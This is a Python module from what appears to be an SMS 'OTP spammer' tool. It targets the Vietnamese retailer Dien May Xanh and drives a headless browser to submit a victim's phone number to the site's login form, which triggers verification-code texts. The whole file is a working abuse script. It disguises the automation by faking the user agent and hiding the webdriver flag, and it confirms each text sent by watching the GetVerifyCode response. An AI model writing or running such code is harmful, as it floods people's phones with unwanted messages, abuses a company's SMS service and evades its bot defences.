"""
DienmayXanh (Điện Máy Xanh) OTP spammer — same MWG platform as TGDD.
Flow: homepage → close popup → click Đăng nhập → fill phone → TIẾP TỤC → OTP sent.
API: GET /lich-su-mua-hang/LoginV2/GetVerifyCode?pn={phone}&op=1
"""
import time
from loguru import logger
from src.base import BaseSpammer

try:
    from playwright.sync_api import sync_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    HAS_PLAYWRIGHT = False


class DienmayxanhSpammer(BaseSpammer):
    name = "DienmayXanh"
    country = "VN"

    _HOME_URL = "https://www.dienmayxanh.com/"

    @staticmethod
    def _format_phone(phone: str) -> str:
        if phone.startswith("+84"):
            return "0" + phone[3:]
        if phone.startswith("84") and len(phone) > 9:
            return "0" + phone[2:]
        return phone

    def send(self, phone: str) -> bool:
        if not HAS_PLAYWRIGHT:
            return False
        formatted = self._format_phone(phone)
        try:
            with sync_playwright() as p:
                browser = p.chromium.launch(
                    headless=True,
                    args=[
                        "--no-sandbox",
                        "--disable-gpu",
                        "--disable-dev-shm-usage",
                        "--disable-blink-features=AutomationControlled",
                        "--disable-extensions",
                        "--no-first-run",
                    ],
                )
                ctx = browser.new_context(
                    user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
                    locale="vi-VN", viewport={"width": 1280, "height": 720},
                )
                ctx.add_init_script("Object.defineProperty(navigator,'webdriver',{get:()=>undefined})")
                page = ctx.new_page()

                otp_sent = False
                def on_resp(resp):
                    nonlocal otp_sent
                    if "GetVerifyCode" in resp.url and resp.status == 200:
                        try:
                            data = resp.json()
                            if data.get("isSuccessful") is True or data.get("statusCode") == 200:
                                otp_sent = True
                        except Exception:
                            otp_sent = True
                page.on("response", on_resp)

                page.goto(self._HOME_URL, wait_until="domcontentloaded", timeout=30000)
                time.sleep(4)

                # Close popup banner (MWG pattern)
                popup_close = page.locator(".popup-banner [class*='close']").first
                if popup_close.count() > 0:
                    try:
                        popup_close.click(force=True)
                        time.sleep(1)
                    except Exception:
                        pass

                # Click Đăng nhập header button (~757, 75) — same MWG layout as TGDD
                page.mouse.click(757, 75)
                time.sleep(3)

                # Fill phone in login form
                phone_inp = page.locator("input[type='tel']").first
                if phone_inp.count() == 0 or not phone_inp.is_visible():
                    browser.close()
                    return False

                phone_inp.click()
                phone_inp.type(formatted, delay=50)
                time.sleep(0.5)

                # Click TIẾP TỤC
                tiep_tuc = page.locator(
                    "button:has-text('TIẾP TỤC'), button:has-text('Tiếp tục'), .btn-primary"
                ).first
                if tiep_tuc.count() > 0 and tiep_tuc.is_visible():
                    tiep_tuc.click()
                    time.sleep(5)

                browser.close()
                return otp_sent
        except Exception as e:
            logger.debug(f"[{self.name}] Error: {e}")
            return False
